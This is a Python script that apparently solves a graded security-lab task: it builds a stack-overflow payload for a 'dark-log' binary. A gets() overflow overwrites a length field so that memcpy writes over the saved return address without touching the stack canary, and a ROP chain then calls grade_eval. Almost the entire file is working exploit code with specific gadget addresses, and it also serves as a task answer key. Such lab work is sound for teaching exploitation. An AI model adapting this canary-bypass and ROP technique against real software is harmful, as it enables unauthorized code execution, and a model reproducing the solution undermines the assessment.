#!/usr/bin/env python3
"""Task 4: build the payload for attack/dark-log.

input() does:

    gets(f.expression);                              // 128-byte buffer
    memcpy(f.logMsg + f.len, f.expression, 128);     // f.len comes from the
                                                     // overlapped struct

By overwriting f.len (offset 256) with 0xa8 but staying below the canary
(offset 280), the memcpy destination becomes f.logMsg + 0xa8 == &retaddr.
Thus the 128 bytes at the start of our input are copied over the return
address (and above) while the input's canary is never touched.

The copied bytes form a ROP chain:
    ret; pop rdi; ret; 4; grade_eval; 0
The extra ret keeps the stack 16-byte aligned.  execution stops with a
segfault after grade_eval() has printed and flushed the message.
"""
import sys
from struct import pack


def p64(value):
    return pack("<Q", value)


RET = 0x4017F4          # ret
POP_RDI = 0x4018A3      # pop rdi; ret
GRADE_EVAL = 0x401677

chain = b""
chain += p64(RET)
chain += p64(POP_RDI)
chain += p64(4)
chain += p64(GRADE_EVAL)
chain += p64(0)

OFFSET_LEN = 0x100   # &f.len - &f.expression
MEMCPY_DEST = 0xA8   # (f.logMsg + 0xa8) == &saved return address
KEEP_BELOW_CANARY = 0x118  # &canary - &f.expression

payload = chain
payload += b"C" * (OFFSET_LEN - len(payload))
payload += pack("<I", MEMCPY_DEST)
assert len(payload) < KEEP_BELOW_CANARY
payload += b"\n"

sys.stdout.buffer.write(payload)
